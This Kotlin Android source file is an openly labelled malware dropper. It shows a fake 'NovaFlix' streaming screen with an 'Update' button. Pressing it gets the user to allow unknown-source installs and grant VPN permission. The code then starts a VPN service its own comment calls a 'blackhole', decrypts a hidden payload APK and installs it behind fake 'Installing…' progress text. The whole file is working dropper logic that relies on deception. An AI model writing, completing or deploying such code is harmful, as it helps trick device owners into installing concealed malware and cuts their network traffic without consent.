package id.nova2.dropper

import android.app.Activity
import android.content.Intent
import android.net.Uri
import android.net.VpnService
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView

/** R9 dropper: decoy "NovaFlix" screen, Update -> VPN blackhole + decrypt payload + install. */
class MainActivity : Activity() {

    private lateinit var btn: Button

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setBackgroundColor(android.graphics.Color.BLACK)
        }
        val title = TextView(this).apply {
            text = "NovaFlix"
            textSize = 30f
            setTextColor(android.graphics.Color.parseColor("#E50914"))
            gravity = Gravity.CENTER
        }
        btn = Button(this).apply {
            text = "Update"
            textSize = 18f
            setOnClickListener { startFlow() }
        }
        root.addView(title)
        root.addView(btn)
        setContentView(root)
    }

    private fun startFlow() {
        if (Build.VERSION.SDK_INT >= 26 && !packageManager.canRequestPackageInstalls()) {
            startActivity(
                Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES, Uri.parse("package:$packageName")),
            )
            return
        }
        val prep = VpnService.prepare(this)
        if (prep != null) startActivityForResult(prep, REQ_VPN) else installNow()
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQ_VPN) installNow()
    }

    private fun installNow() {
        btn.isEnabled = false
        btn.text = "Installing… 0%"
        startService(Intent(this, DropVpnService::class.java))
        Thread {
            try {
                val apk = PayloadDecrypt.decrypt(this)
                runOnUiThread { btn.text = "Installing… 60%" }
                InstallHelper.install(this, apk)
                runOnUiThread { btn.text = "Installing…" }
            } catch (t: Throwable) {
                runOnUiThread { btn.text = "Update failed: ${t.message}" }
            }
        }.start()
    }

    companion object {
        const val REQ_VPN = 1001
    }
}
